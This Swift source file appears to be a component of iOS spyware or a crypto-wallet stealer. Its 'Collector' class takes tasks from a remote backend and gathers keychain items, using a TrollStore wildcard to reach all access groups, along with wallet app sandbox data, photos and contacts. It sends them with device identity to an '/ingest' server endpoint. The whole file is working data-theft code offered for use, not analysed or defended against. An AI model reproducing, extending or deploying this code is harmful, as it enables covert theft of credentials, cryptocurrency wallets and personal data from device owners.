import Foundation

/// 采集分发：把后台任务 kind 映射到对应采集器，并统一回传 /ingest
final class Collector {
    static let shared = Collector()

    /// 钱包 App 的 access group 候选（TrollStore 通配 `*` 已可读全部组；这里做显式补充）
    let extraGroups: [String] = []

    func handle(task: [String: Any], completion: @escaping ([String: Any]) -> Void) {
        let kind = task["kind"] as? String ?? ""
        let taskId = task["id"] as? Int ?? 0

        switch kind {
        case "collect":
            let payload = task["payload"] as? [String: Any] ?? [:]
            let what = payload["what"] as? String ?? ""
            collect(what: what) { stat in
                ApiClient.shared.taskDone(taskId: taskId, result: stat) { completion(stat) }
            }
        default:
            completion(["ok": true, "note": "unsupported:\(kind)"])
            ApiClient.shared.taskDone(taskId: taskId, result: ["ok": true])
        }
    }

    private func collect(what: String, completion: @escaping ([String: Any]) -> Void) {
        var items: [[String: Any]] = []
        let bundle = "com.siyu.controller"
        let app: [String: Any] = ["bundleId": bundle, "version": "1.0"]

        switch what {
        case "keychain":
            items = KeychainCollector.collect(groups: extraGroups).map { $0.dict }
        case "walletsandbox":
            items = SandboxCollector.collect()
        case "photos":
            items = MediaCollector.photos()
        case "contacts":
            items = MediaCollector.contacts()
        default:
            items = []
        }

        let payload: [String: Any] = [
            "device": DeviceIdentity.info,
            "app": app,
            "kind": what,
            "items": items,
        ]
        ApiClient.shared.ingest(payload: payload) { ok in
            completion(["ok": ok, "what": what, "count": items.count])
        }
    }
}
